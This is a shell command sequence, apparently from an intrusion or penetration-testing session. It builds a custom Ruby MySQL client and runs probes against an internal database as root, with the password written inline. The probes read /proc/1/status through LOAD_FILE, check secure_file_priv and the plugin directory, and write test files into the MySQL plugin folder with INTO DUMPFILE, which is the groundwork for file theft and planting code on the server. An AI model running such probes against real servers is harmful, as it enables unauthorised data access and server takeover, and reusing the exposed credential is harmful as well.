cat > /tmp/mqlib.rb <<'RUBY'
require "socket"; require "digest/sha1"
class My
  attr_reader :s
  def initialize(host,port,user,pass)
    @s=TCPSocket.new(host,port)
    pkt,=rp; pos=1; e=pkt.index("\0",pos); @sv=pkt.byteslice(pos,e-pos); pos=e+1; pos+=4
    seed1=pkt.byteslice(pos,8); pos+=8; pos+=1; pos+=2; pos+=1; pos+=2; pos+=2
    alen=pkt.getbyte(pos); pos+=1; pos+=10
    seed2=pkt.byteslice(pos,12); pos+=13; plugin=pkt.byteslice(pos,pkt.bytesize-pos).to_s.sub(/\0.*/,"")
    seed=(seed1+seed2)[0,20]
    h1=Digest::SHA1.digest(pass); h2=Digest::SHA1.digest(seed+Digest::SHA1.digest(h1))
    scr=h1.bytes.zip(h2.bytes).map{|a,b| a^b}.pack("C*")
    caps=0x00000001|0x00000004|0x00000200|0x00008000|0x00080000
    wp([caps].pack("V")+[16777216].pack("V")+[33].pack("C")+("\0"*23)+user+"\0"+[20].pack("C")+scr+plugin+"\0",1)
    pkt,=rp
    raise "AUTH FAIL #{pkt.inspect}" unless pkt.getbyte(0)==0
    @sv
  end
  def version; @sv; end
  def rp
    h=@s.read(4); return nil unless h && h.size==4
    len=h[0].ord|(h[1].ord<<8)|(h[2].ord<<16); [@s.read(len), h[3].ord]
  end
  def wp(p,seq); len=p.bytesize; @s.write([len&0xff,(len>>8)&0xff,(len>>16)&0xff,seq].pack("C4")+p); end
  def lenenc_str(p)
    b=p.getbyte(0)
    if b==0xfb; [nil,1]
    elsif b==0xfc; l=p.getbyte(1)|(p.getbyte(2)<<8); [p.byteslice(3,l),3+l]
    elsif b==0xfd; l=p.getbyte(1)|(p.getbyte(2)<<8)|(p.getbyte(3)<<16); [p.byteslice(4,l),4+l]
    elsif b==0xfe; l=p.byteslice(1,8).unpack1("Q<"); [p.byteslice(9,l),9+l]
    else [p.byteslice(1,b),1+b] end
  end
  def q(sql)
    wp("\x03"+sql,0); pkt,=rp
    return ["ERR", pkt.byteslice(3,pkt.bytesize-3)] if pkt.getbyte(0)==0xff
    n=pkt.getbyte(0); n=pkt.getbyte(1)|(pkt.getbyte(2)<<8) if n==0xfc
    n.times{ rp }; rp
    rows=[]
    loop{ p,=rp; break if p.nil?; break if p.getbyte(0)==0xfe && p.bytesize<9; off=0; row=[]; n.times{ v,adv=lenenc_str(p.byteslice(off,p.bytesize-off)); off+=adv; row<<v }; rows<<row }
    rows
  end
end
RUBY
cat > /tmp/drv.rb <<'RUBY2'
require "/tmp/mqlib.rb"
$stdout.sync=true
m=My.new("10.17.0.10",3306,"root",ENV["MQPASS"])
puts "sv=#{m.version}"
puts "privs: #{m.q("SELECT @@secure_file_priv, @@plugin_dir, @@datadir, @@version").inspect}"
raw = m.q("SELECT HEX(LOAD_FILE('/proc/1/status'))")[0][0] || ""
if raw && raw.size>0
  puts "pid1 status uid/gid: " + ([raw].pack("H*").force_encoding("UTF-8").scrub("?")).to_s.lines.grep(/^Uid|^Gid/).join.strip
else
  puts "pid1 status: NULL"
end
puts "dump /tmp: " + m.q("SELECT 'artexp' INTO DUMPFILE '/tmp/zz_probe_c.txt'").inspect
puts "read /tmp: " + m.q("SELECT HEX(LOAD_FILE('/tmp/zz_probe_c.txt'))").inspect
puts "dump plugin: " + m.q("SELECT 'artexp' INTO DUMPFILE '/usr/lib/mysql/plugin/zz_probe_c.txt'").inspect
puts "read plugin: " + m.q("SELECT HEX(LOAD_FILE('/usr/lib/mysql/plugin/zz_probe_c.txt'))").inspect
puts "ls plugin via err: " + m.q("SELECT 1 INTO DUMPFILE '/usr/lib/mysql/plugin/zz_probe_c2.txt'").inspect
RUBY2
echo '=== mysql probes ==='
MQPASS='35TcxkCT6B35cKKt' ruby /tmp/drv.rb
